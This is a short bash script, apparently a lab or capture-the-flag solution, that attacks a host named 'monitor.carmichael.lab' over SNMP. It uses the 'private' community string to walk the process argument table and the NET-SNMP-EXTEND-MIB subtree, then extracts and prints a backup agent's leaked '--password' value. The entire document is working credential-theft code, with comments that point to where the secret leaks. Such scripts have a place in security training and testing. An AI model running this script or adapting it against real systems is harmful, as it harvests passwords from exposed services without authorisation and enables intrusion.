#!/bin/bash

TARGET="monitor.carmichael.lab"
COMMUNITY="private"

# Walk the process command-line table (hrSWRunParameters) first
PROCESS_ARGS=$(snmpwalk -v2c -c "${COMMUNITY}" "${TARGET}" \
    1.3.6.1.2.1.25.4.2.1.5 2>/dev/null)

# Walk the NET-SNMP-EXTEND-MIB subtree, where the backup-agent command
# line (and its --password argument) is actually leaked
EXTEND_OUTPUT=$(snmpwalk -v2c -c "${COMMUNITY}" "${TARGET}" \
    1.3.6.1.4.1.8072.1.3 2>/dev/null)

SECRET=$(printf '%s\n%s\n' "${PROCESS_ARGS}" "${EXTEND_OUTPUT}" \
    | grep -oE -- '--password [^ ]+' \
    | awk '{print $2}' \
    | head -n1)

echo "${SECRET}"
